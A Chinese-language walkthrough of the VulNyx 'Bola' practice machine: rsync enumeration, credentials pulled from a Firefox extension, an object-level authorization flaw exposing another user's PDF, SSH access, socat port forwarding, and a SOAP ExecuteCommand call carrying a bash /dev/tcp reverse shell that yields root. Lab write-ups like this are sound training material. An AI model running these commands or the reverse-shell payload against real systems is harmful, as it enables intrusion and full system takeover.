---
date: 2025-02-07T16:48:28+08:00
title : 'Vulnyx-Bola'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.49 -p 22,80,873 -o nmapscan/nmap_tcp
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 9.2p1 Debian 2+deb12u4 (protocol 2.0)
| ssh-hostkey:
|   256 65:bb:ae:ef:71:d4:b5:c5:8f:e7:ee:dc:0b:27:46:c2 (ECDSA)
|_  256 ea:c8:da:c8:92:71:d8:8e:08:47:c0:66:e0:57:46:49 (ED25519)
80/tcp  open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: VulNyx | Offensive Security Playground
873/tcp open  rsync   (protocol version 32)
MAC Address: 08:00:27:A1:09:97 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl -iv http://192.168.1.49/
*   Trying 192.168.1.49:80...
* Connected to 192.168.1.49 (192.168.1.49) port 80
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.1.49
> User-Agent: curl/8.11.1
> Accept: */*
>
* Request completely sent off
< HTTP/1.1 302 Found
HTTP/1.1 302 Found
< Date: Sat, 08 Feb 2025 16:44:58 GMT
Date: Sat, 08 Feb 2025 16:44:58 GMT
< Server: Apache/2.4.62 (Debian)
Server: Apache/2.4.62 (Debian)
< Location: http://bola.nyx
Location: http://bola.nyx
< Content-Length: 0
Content-Length: 0
< Content-Type: text/html; charset=UTF-8
Content-Type: text/html; charset=UTF-8
<

* Connection #0 to host 192.168.1.49 left intact
```

找到域名 bola.nyx

```text
$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.49    bola.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters



$ rsync -av rsync://192.168.1.49/extensions/ ./local_dir/
receiving incremental file list
created directory ./local_dir
./
Password_manager_FirefoxExtension-VulNyx.pdf
password_manager.zip

sent 65 bytes  received 124,610 bytes  249,350.00 bytes/sec
total size is 124,364  speedup is 1.00

$ for i in $(cat /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt);do echo $i;rsync -av --list-only rsync://192.168.1.49/$i 2>&1| grep -Pv 'Unknown|error';done
...
extensions
receiving incremental file list
drwxr-xr-x          4,096 2025/02/05 11:43:23 .
-rw-r--r--         93,553 2025/02/05 10:42:57 Password_manager_FirefoxExtension-VulNyx.pdf
-rw-r--r--         30,811 2025/02/05 10:31:41 password_manager.zip

sent 20 bytes  received 137 bytes  314.00 bytes/sec
total size is 124,364  speedup is 792.13
...
```

一直跑到有内容之后结束

```text
$ rsync -av rsync://192.168.1.49/extensions/password_manager.zip ./
$ rsync -av rsync://192.168.1.49/extensions/Password_manager_FirefoxExtension-VulNyx.pdf ./
```

打开 pdf 里面教你如何使用 password_manager.zip 这个插件。

```text
$ unzip password_manager.zip
Archive:  password_manager.zip
  inflating: background.js
  inflating: icon.png
  inflating: manifest.json
  inflating: popup.html
  inflating: popup.js
  inflating: styles.css

$ cat background.js
// Initialize default passwords on installation
browser.runtime.onInstalled.addListener(() => {
    const defaultPasswords = [
        { site: "bola.nyx", username: "jackie0x17@nyx.com", password: "sbIJ0x9g{C3`" }
    ];

    // Check if passwords already exist in storage
    browser.storage.local.get("passwords").then(result => {
        if (!result.passwords || result.passwords.length === 0) {
            browser.storage.local.set({ passwords: defaultPasswords }).then(() => {
                console.log("Default passwords initialized.");
            });
        }
    });
});
```

获得一组凭据

```text
jackie0x17@nyx.com:sbIJ0x9g{C3`
```

登录一下

看到有个 PDF ，里面讲了 WSDL 服务

```text
http://bola.nyx/.well-known/openid-configuration
```

openid-configuration 是 OAuth 2.0 - OpenID Connect 的配置文件。 比如 Google 的 OpenID Connect 的配置文件是：https://accounts.google.com/.well-known/openid-configuration

```text
$ curl http://bola.nyx/.well-known/openid-configuration
{
    "issuer": "https:\/\/bola.nyx",
    "authorization_endpoint": "https:\/\/bola.nyx\/auth",
    "token_endpoint": "https:\/\/bola.nyx\/token",
    "userinfo_endpoint": "https:\/\/bola.nyx\/userinfo",
    "jwks_uri": "https:\/\/bola.nyx\/jwks.json",
    "response_types_supported": [
        "code",
        "token",
        "id_token"
    ],
    "grant_types_supported": [
        "authorization_code",
        "implicit"
    ],
    "subject_types_supported": [
        "public"
    ],
    "id_token_signing_alg_values_supported": [
        "RS256"
    ],
    "scopes_supported": [
        "openid",
        "profile",
        "email"
    ],
    "claims_supported": [
        "sub",
        "name",
        "email"
    ],
    "userinfo": [
        {
            "sub": "d4t4s3c",
            "name": "d4t4s3c",
            "email": "d4t4s3c@nyx.com"
        },
        {
            "sub": "jackie0x17",
            "name": "jackie0x17",
            "email": "jackie0x17@nyx.com"
        },
        {
            "sub": "ct0l4",
            "name": "ct0l4",
            "email": "ct0l4@nyx.com"
        }
    ]
}

$ echo -n "jackie0x17" | md5sum
115a2cf084dd7e70a91187f799a7d5a8  -
$ echo -n "ct0l4" | md5sum
4a8f81d01d65d3468955191045816c85  -
$ echo -n "d4t4s3c" | md5sum
97035ded598faa2ce8ff63f7f9dd3b70  -
```

浏览器访问:

```text
http://bola.nyx/download.php?file_name=97035ded598faa2ce8ff63f7f9dd3b70.pdf
```

验证后获得一组凭据

```text
d4t4s3c:VulNyxtestinglogin123

$ ssh d4t4s3c@192.168.1.49
d4t4s3c@192.168.1.49's password: VulNyxtestinglogin123
d4t4s3c@bola:~$ id
uid=1000(d4t4s3c) gid=1000(pijusmagnifikus) groups=1000(pijusmagnifikus),1003(d4t4s3c)

d4t4s3c@bola:~$ cat user.txt
4e62a268197ebd869b7bafe859e35d00
```

既然是 python 执行的，查下进程：

```text
d4t4s3c@bola:~$ ps aux | grep python
root         331  0.0  1.7  78356 35084 ?        S    10:42   0:03 /usr/bin/python3 server.py
d4t4s3c     3714  0.0  0.1   6332  2112 pts/0    S+   13:13   0:00 grep python

d4t4s3c@bola:~$ ss -luntp
Netid      State       Recv-Q      Send-Q            Local Address:Port             Peer Address:Port      Process
udp        UNCONN      0           0                       0.0.0.0:68                    0.0.0.0:*
tcp        LISTEN      0           80                    127.0.0.1:3306                  0.0.0.0:*
tcp        LISTEN      0           5                       0.0.0.0:873                   0.0.0.0:*
tcp        LISTEN      0           5                     127.0.0.1:9000                  0.0.0.0:*
tcp        LISTEN      0           128                     0.0.0.0:22                    0.0.0.0:*
tcp        LISTEN      0           5                          [::]:873                      [::]:*
tcp        LISTEN      0           511                           *:80                          *:*
tcp        LISTEN      0           128                        [::]:22                       [::]:*
```

把 9000 端口转出来：

```text
d4t4s3c@bola:~$ ./socat TCP-LISTEN:7000,fork TCP4:127.0.0.1:9000 &

$ nmap 192.168.1.49 -p 7000 -sVC -O
PORT     STATE SERVICE VERSION
7000/tcp open  http    WSGIServer 0.2 (Python 3.11.2)
|_http-server-header: WSGIServer/0.2 CPython/3.11.2
|_http-title: Site doesn't have a title (text/xml; charset=utf-8).
MAC Address: 08:00:27:A1:09:97 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

$ curl http://192.168.1.49:7000/wsdl
<definitions name="VulNyxSOAP"
   targetNamespace="http://localhost/wsdl/VulNyxSOAP.wsdl"
   xmlns="http://schemas.xmlsoap.org/wsdl/"
   xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/"
   xmlns:tns="http://localhost/wsdl/VulNyxSOAP.wsdl"
   xmlns:xsd="http://www.w3.org/2001/XMLSchema">

   <message name="LoginRequest">
      <part name="username" element="username"/>
      <part name="password" element="password"/>
   </message>

   <message name="LoginResponse">
      <part name="status" type="string"/>
   </message>

   <message name="ExecuteCommandRequest">
      <part name="cmd" element="cmd"/>
   </message>

   <message name="ExecuteCommandResponse">
      <part name="output" element="cmd"/>
   </message>

   <portType name="VulNyxSOAPPortType">
      <operation name="Login">
         <input message="tns:LoginRequest"/>
         <output message="tns:LoginResponse"/>
      </operation>
      <operation name="ExecuteCommand">
         <input message="tns:ExecuteCommandRequest"/>
         <output message="tns:ExecuteCommandResponse"/>
      </operation>
   </portType>

   <binding name="VulNyxSOAPBinding" type="tns:VulNyxSOAPPortType">
      <soap:binding style="rpc"
         transport="http://schemas.xmlsoap.org/soap/http"/>
      <operation name="Login">
         <soap:operation soapAction="Login"/>
         <input>
            <soap:body use="literal"/>
         </input>
         <output>
            <soap:body use="literal"/>
         </output>
      </operation>
      <operation name="ExecuteCommand">
         <soap:operation soapAction="ExecuteCommand"/>
         <input>
            <soap:body use="literal"/>
         </input>
         <output>
            <soap:body use="literal"/>
         </output>
      </operation>
   </binding>

   <service name="VulNyxSOAP">
      <port binding="tns:VulNyxSOAPBinding" name="VulNyxSOAPPort">
         <soap:address location="http://localhost:9000/wsdl/" />
      </port>
   </service>
</definitions>
```

很显然有一个是 ExecuteCommandRequest ，可以执行命令。

那具体的定义我们找下：

以下我使用 apifox 方便操作和阅读，所有操作都会给出相应的 curl 命令

```text
$ curl http://192.168.1.49:7000/wsdl/VulNyxSOAP.wsdl
<?xml version='1.0' encoding='UTF-8'?>
<wsdl:definitions xmlns:xs="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:plink="http://schemas.xmlsoap.org/ws/2003/05/partner-link/" xmlns:wsdlsoap11="http://schemas.xmlsoap.org/wsdl/soap/" xmlns:wsdlsoap12="http://schemas.xmlsoap.org/wsdl/soap12/" xmlns:wsdl="http://schemas.xmlsoap.org/wsdl/" xmlns:soap11enc="http://schemas.xmlsoap.org/soap/encoding/" xmlns:soap11env="http://schemas.xmlsoap.org/soap/envelope/" xmlns:soap12env="http://www.w3.org/2003/05/soap-envelope" xmlns:soap12enc="http://www.w3.org/2003/05/soap-encoding" xmlns:wsa="http://schemas.xmlsoap.org/ws/2003/03/addressing" xmlns:xop="http://www.w3.org/2004/08/xop/include" xmlns:http="http://schemas.xmlsoap.org/wsdl/http/" xmlns:tns="http://localhost/wsdl" targetNamespace="http://localhost/wsdl" name="Application">
    <wsdl:types>
        <xs:schema targetNamespace="http://localhost/wsdl" elementFormDefault="qualified">
            <xs:complexType name="ExecuteCommand">
                <xs:sequence>
                    <xs:element name="cmd" type="xs:string" minOccurs="0" nillable="true"/>
                </xs:sequence>
            </xs:complexType>
            <xs:complexType name="ExecuteCommandResponse">
                <xs:sequence>
                    <xs:element name="ExecuteCommandResult" type="xs:string" minOccurs="0" nillable="true"/>
                </xs:sequence>
            </xs:complexType>
            <xs:complexType name="Login">
                <xs:sequence>
                    <xs:element name="username" type="xs:string" minOccurs="0" nillable="true"/>
                    <xs:element name="password" type="xs:string" minOccurs="0" nillable="true"/>
                </xs:sequence>
            </xs:complexType>
            <xs:complexType name="LoginResponse">
                <xs:sequence>
                    <xs:element name="LoginResult" type="xs:string" minOccurs="0" nillable="true"/>
                </xs:sequence>
            </xs:complexType>
            <xs:element name="ExecuteCommand" type="tns:ExecuteCommand"/>
            <xs:element name="ExecuteCommandResponse" type="tns:ExecuteCommandResponse"/>
            <xs:element name="Login" type="tns:Login"/>
            <xs:element name="LoginResponse" type="tns:LoginResponse"/>
        </xs:schema>
    </wsdl:types>
    <wsdl:message name="Login">
        <wsdl:part name="Login" element="tns:Login"/>
    </wsdl:message>
    <wsdl:message name="LoginResponse">
        <wsdl:part name="LoginResponse" element="tns:LoginResponse"/>
    </wsdl:message>
    <wsdl:message name="ExecuteCommand">
        <wsdl:part name="ExecuteCommand" element="tns:ExecuteCommand"/>
    </wsdl:message>
    <wsdl:message name="ExecuteCommandResponse">
        <wsdl:part name="ExecuteCommandResponse" element="tns:ExecuteCommandResponse"/>
    </wsdl:message>
    <wsdl:service name="VulNyxSOAP">
        <wsdl:port name="Application" binding="tns:Application">
            <wsdlsoap11:address location="http://192.168.1.49:7000/wsdl/VulNyxSOAP"/>
        </wsdl:port>
    </wsdl:service>
    <wsdl:portType name="Application">
        <wsdl:operation name="Login" parameterOrder="Login">
            <wsdl:input name="Login" message="tns:Login"/>
            <wsdl:output name="LoginResponse" message="tns:LoginResponse"/>
        </wsdl:operation>
        <wsdl:operation name="ExecuteCommand" parameterOrder="ExecuteCommand">
            <wsdl:input name="ExecuteCommand" message="tns:ExecuteCommand"/>
            <wsdl:output name="ExecuteCommandResponse" message="tns:ExecuteCommandResponse"/>
        </wsdl:operation>
    </wsdl:portType>
    <wsdl:binding name="Application" type="tns:Application">
        <wsdlsoap11:binding style="document" transport="http://schemas.xmlsoap.org/soap/http"/>
        <wsdl:operation name="Login">
            <wsdlsoap11:operation soapAction="Login" style="document"/>
            <wsdl:input name="Login">
                <wsdlsoap11:body use="literal"/>
            </wsdl:input>
            <wsdl:output name="LoginResponse">
                <wsdlsoap11:body use="literal"/>
            </wsdl:output>
        </wsdl:operation>
        <wsdl:operation name="ExecuteCommand">
            <wsdlsoap11:operation soapAction="ExecuteCommand" style="document"/>
            <wsdl:input name="ExecuteCommand">
                <wsdlsoap11:body use="literal"/>
            </wsdl:input>
            <wsdl:output name="ExecuteCommandResponse">
                <wsdlsoap11:body use="literal"/>
            </wsdl:output>
        </wsdl:operation>
    </wsdl:binding>
</wsdl:definitions>
```

或者

里面 Application 的 Address 是 http://bola.nyx:7000/http%3A//localhost/wsdl/VulNyxSOAP

```text
$ curl http://bola.nyx:7000/http%3A//localhost/wsdl/VulNyxSOAP
<?xml version='1.0' encoding='UTF-8'?>
<soap11env:Envelope xmlns:soap11env="http://schemas.xmlsoap.org/soap/envelope/">
    <soap11env:Body>
        <soap11env:Fault>
            <faultcode>soap11env:Client.RequestNotAllowed</faultcode>
            <faultstring>You must issue a POST request with the Content-Type header properly set.</faultstring>
            <faultactor></faultactor>
        </soap11env:Fault>
    </soap11env:Body>
</soap11env:Envelope>


$ curl -X POST --data '<?xml version="1.0" encoding="UTF-8"?>
<soap11env:Envelope xmlns:soap11env="http://schemas.xmlsoap.org/soap/envelope/" xmlns:wsdl="http://localhost/wsdl">
   <soap11env:Body>
      <wsdl:ExecuteCommand>
         <wsdl:cmd>id</wsdl:cmd>
      </wsdl:ExecuteCommand>
   </soap11env:Body>
</soap11env:Envelope>' http://192.168.1.32:7000/wsdl/VulNyxSOAP.wsdl
```

以下是一个反弹shell，需要 xml 转义

```text
<?xml version="1.0" encoding="UTF-8"?>
<soap11env:Envelope xmlns:soap11env="http://schemas.xmlsoap.org/soap/envelope/" xmlns:wsdl="http://localhost/wsdl">
   <soap11env:Body>
      <wsdl:ExecuteCommand>
         <wsdl:cmd>bash -c 'bash -i &gt;&amp; /dev/tcp/192.168.1.32/4444 0&gt;&amp;1'</wsdl:cmd>
      </wsdl:ExecuteCommand>
   </soap11env:Body>
</soap11env:Envelope>

$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.49] 45796
bash: cannot set terminal process group (327): Inappropriate ioctl for device
bash: no job control in this shell
root@bola:~# id
uid=0(root) gid=0(root) groups=0(root)

root@bola:~# cat root.txt
8930fba2c5f4da4e76ceb626f8f5454a
```

原页链接（显示文字与地址不同）

```text
http://bola.nyx:7000/http%3A/localhost/wsdl/VulNyxSOAP
```
